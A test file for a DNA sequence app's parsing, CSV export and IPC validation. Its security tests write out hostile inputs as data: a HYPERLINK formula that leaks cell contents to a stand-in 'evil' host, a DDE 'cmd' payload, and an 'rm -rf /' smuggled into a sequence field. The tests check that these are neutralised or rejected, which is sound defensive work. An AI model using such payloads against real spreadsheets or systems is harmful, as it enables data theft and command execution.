import { describe, expect, it } from "vitest";
import { csvCell } from "../src/shared/csv";
import { BatchRequest, ExportRequest, ScoreRequest } from "../src/shared/ipc";
import {
  MAX_BATCH, MAX_SEQUENCE_LENGTH, composition, gcContent, normalizeSequence, parseFasta, reverseComplement, validateSequence
} from "../src/shared/sequence";

// Deterministic PRNG so failures are reproducible.
function rng(seed: number) {
  let s = seed >>> 0;
  return () => ((s = (Math.imul(s, 1664525) + 1013904223) >>> 0) / 4294967296);
}
const ALPHABET = ["A", "C", "G", "T", "N", "a", "c", "g", "t", "n", "U", "X", "-", "*", " ", "\t", "\r", "\n", ">", ";", "1", "9",
  "\u0000", "‮", "é", "🧬", "\\", "'", '"', ",", "=", "@", "+"];
const randString = (r: () => number, max: number) => {
  let out = "";
  const n = Math.floor(r() * max);
  for (let i = 0; i < n; i++) out += ALPHABET[Math.floor(r() * ALPHABET.length)];
  return out;
};
const randDna = (r: () => number, n: number, alpha = "ACGT") => Array.from({ length: n }, () => alpha[Math.floor(r() * alpha.length)]).join("");

describe("sequence utilities under random and hostile input", () => {
  it("never throw and keep invariants on 5,000 random strings", () => {
    const r = rng(1);
    for (let i = 0; i < 5000; i++) {
      const raw = randString(r, 300);
      const norm = normalizeSequence(raw);
      expect(norm.sequence).toBe(norm.sequence.toUpperCase());
      expect(/[\s\d]/.test(norm.sequence)).toBe(false);
      const v = validateSequence(norm.sequence);
      const clean = norm.invalidChars.length === 0 && norm.sequence.length > 0 && norm.sequence.length <= MAX_SEQUENCE_LENGTH;
      expect(v.ok).toBe(clean); // validation agrees exactly with the normaliser's report
      const recs = parseFasta(raw);
      for (const rec of recs) { expect(rec.sequence.length).toBeGreaterThan(0); expect(typeof rec.id).toBe("string"); }
    }
  });

  it("reverse complement is an involution that preserves length and composition counts", () => {
    const r = rng(2);
    for (let i = 0; i < 2000; i++) {
      const s = randDna(r, 1 + Math.floor(r() * 200), "ACGTN");
      const rc = reverseComplement(s);
      expect(rc.length).toBe(s.length);
      expect(reverseComplement(rc)).toBe(s);
      const a = composition(s), b = composition(rc);
      expect(b.A).toBe(a.T); expect(b.T).toBe(a.A); expect(b.C).toBe(a.G); expect(b.G).toBe(a.C); expect(b.N).toBe(a.N);
      expect(Object.values(a).reduce((x, y) => x + y, 0)).toBe(s.length);
    }
  });

  it("GC content stays in [0,1] and is strand-invariant", () => {
    const r = rng(3);
    for (let i = 0; i < 2000; i++) {
      const s = randDna(r, 1 + Math.floor(r() * 150), "ACGTN");
      const g = gcContent(s);
      expect(g).toBeGreaterThanOrEqual(0); expect(g).toBeLessThanOrEqual(1);
      expect(gcContent(reverseComplement(s))).toBeCloseTo(g, 12);
    }
  });

  it("parses a 16 MB single-line input quickly", () => {
    const t0 = performance.now();
    const text = ">big\n" + "ACGT".repeat(4_000_000);
    const recs = parseFasta(text);
    expect(recs).toHaveLength(1);
    expect(recs[0].sequence.length).toBe(16_000_000);
    expect(performance.now() - t0).toBeLessThan(3000);
  });

  it("bounds the work on a file with a million records", () => {
    const text = ">a\nA\n".repeat(1_000_000);
    const t0 = performance.now();
    const recs = parseFasta(text, MAX_BATCH + 1);
    expect(recs.length).toBe(MAX_BATCH + 2); // stops just past the cap, so callers can detect truncation
    expect(performance.now() - t0).toBeLessThan(5000);
  });

  it("handles ids that look like object-prototype keys", () => {
    const recs = parseFasta(">__proto__\nACGT\n>constructor\nACGT\n>toString\nACGT");
    expect(recs.map((x) => x.id)).toEqual(["__proto__", "constructor", "toString"]);
    expect(({} as Record<string, unknown>)["polluted"]).toBeUndefined();
  });

  it("handles CRLF, mixed endings, comments and blank lines", () => {
    const recs = parseFasta(">a\r\nAC\r\nGT\r\n;comment\r\n\r\n>b\nTT\n");
    expect(recs).toEqual([{ id: "a", sequence: "ACGT" }, { id: "b", sequence: "TT" }]);
  });
});

describe("CSV export is safe against formula injection", () => {
  it.each(["=1+1", "+1+1", "-1+1", "@SUM(A1)", "\t=1", "\r=1", '=HYPERLINK("http://evil/?"&A2,"x")', "=cmd|' /C calc'!A0"])(
    "neutralizes %j", (cell) => {
      const out = csvCell(cell);
      const unquoted = out.startsWith('"') ? out.slice(1, -1).replace(/""/g, '"') : out;
      expect(unquoted.startsWith("'")).toBe(true); // a leading apostrophe makes spreadsheets treat it as text
      expect(/^[=+\-@\t\r]/.test(unquoted)).toBe(false);
    });

  it("does not mangle ordinary values and quotes commas, quotes and newlines", () => {
    expect(csvCell("chr1:1000-1070")).toBe("chr1:1000-1070");
    expect(csvCell(0.123456)).toBe("0.123456");
    expect(csvCell(-0.5)).toBe("-0.5"); // real negative numbers stay numeric
    expect(csvCell(null)).toBe("");
    expect(csvCell("a,b")).toBe('"a,b"');
    expect(csvCell('say "hi"')).toBe('"say ""hi"""');
    expect(csvCell("line1\nline2")).toBe('"line1\nline2"');
    expect(csvCell("line1\r\nline2")).toBe('"line1\r\nline2"');
  });

  it("round-trips arbitrary text through a CSV reader without creating extra rows or columns", () => {
    const r = rng(4);
    const parseCsvLine = (s: string) => {
      const cells: string[] = []; let cur = ""; let q = false;
      for (let i = 0; i < s.length; i++) {
        const c = s[i];
        if (q) { if (c === '"') { if (s[i + 1] === '"') { cur += '"'; i++; } else q = false; } else cur += c; }
        else if (c === '"') q = true; else if (c === ",") { cells.push(cur); cur = ""; } else cur += c;
      }
      cells.push(cur); return cells;
    };
    for (let i = 0; i < 1000; i++) {
      const a = randString(r, 40), b = randString(r, 40);
      const cells = parseCsvLine([csvCell(a), csvCell(b)].join(","));
      expect(cells).toHaveLength(2);
      // Exactly one transformation is allowed: a leading formula trigger gets a single-quote prefix. Nothing else changes.
      const expected = (x: string) => (/^[=+\-@\t\r]/.test(x) ? `'${x}` : x);
      expect(cells[0]).toBe(expected(a)); expect(cells[1]).toBe(expected(b));
    }
  });
});

describe("IPC schemas reject malformed renderer messages", () => {
  const ok = "ACGT".repeat(17) + "AC";
  it("score request", () => {
    expect(ScoreRequest.safeParse({ sequence: ok }).success).toBe(true);
    for (const bad of [{}, { sequence: "" }, { sequence: "acgt" }, { sequence: "ACGU" }, { sequence: ok + "\n" }, { sequence: "A".repeat(MAX_SEQUENCE_LENGTH + 1) },
      { sequence: 123 }, { sequence: null }, { sequence: ["ACGT"] }, { sequence: { toString: () => "ACGT" } }, null, undefined, "ACGT", [], 5])
      expect(ScoreRequest.safeParse(bad).success).toBe(false);
  });
  it("batch request limits", () => {
    const item = (i: number) => ({ id: `s${i}`, sequence: ok });
    expect(BatchRequest.safeParse({ jobId: "j", items: Array.from({ length: MAX_BATCH }, (_, i) => item(i)) }).success).toBe(true);
    expect(BatchRequest.safeParse({ jobId: "j", items: Array.from({ length: MAX_BATCH + 1 }, (_, i) => item(i)) }).success).toBe(false);
    expect(BatchRequest.safeParse({ jobId: "j", items: [] }).success).toBe(false);
    expect(BatchRequest.safeParse({ jobId: "", items: [item(1)] }).success).toBe(false);
    expect(BatchRequest.safeParse({ jobId: "x".repeat(65), items: [item(1)] }).success).toBe(false);
    expect(BatchRequest.safeParse({ jobId: "j", items: [{ id: "x".repeat(257), sequence: ok }] }).success).toBe(false);
    expect(BatchRequest.safeParse({ jobId: "j", items: [{ id: "a", sequence: "ACGT; rm -rf /" }] }).success).toBe(false);
  });
  it("export request limits and unknown-field stripping", () => {
    const row = { id: "a", length: 70, gc: 0.5, label: 1, p1: 0.9 };
    expect(ExportRequest.safeParse({ format: "csv", rows: [row] }).success).toBe(true);
    expect(ExportRequest.safeParse({ format: "exe", rows: [row] }).success).toBe(false);
    expect(ExportRequest.safeParse({ format: "csv", rows: [{ ...row, p1: 1.5 }] }).success).toBe(false);
    expect(ExportRequest.safeParse({ format: "csv", rows: [{ ...row, length: -1 }] }).success).toBe(false);
    expect(ExportRequest.safeParse({ format: "csv", rows: [{ ...row, gc: NaN }] }).success).toBe(false);
    const parsed = ExportRequest.parse({ format: "json", rows: [{ ...row, evil: "x" }] });
    expect(Object.keys(parsed.rows[0])).not.toContain("evil");
  });
  it("never throws on 3,000 random JSON-ish payloads", () => {
    const r = rng(5);
    const junk = (): unknown => {
      const t = Math.floor(r() * 7);
      if (t === 0) return randString(r, 50); if (t === 1) return r() * 1e9; if (t === 2) return null; if (t === 3) return [junk(), junk()];
      if (t === 4) return { sequence: randString(r, 80), jobId: randString(r, 10), items: [junk()], format: randString(r, 4), rows: [junk()] };
      if (t === 5) return { id: junk(), sequence: junk() }; return r() > 0.5;
    };
    for (let i = 0; i < 3000; i++) {
      const v = junk();
      expect(() => { ScoreRequest.safeParse(v); BatchRequest.safeParse(v); ExportRequest.safeParse(v); }).not.toThrow();
    }
  });
});
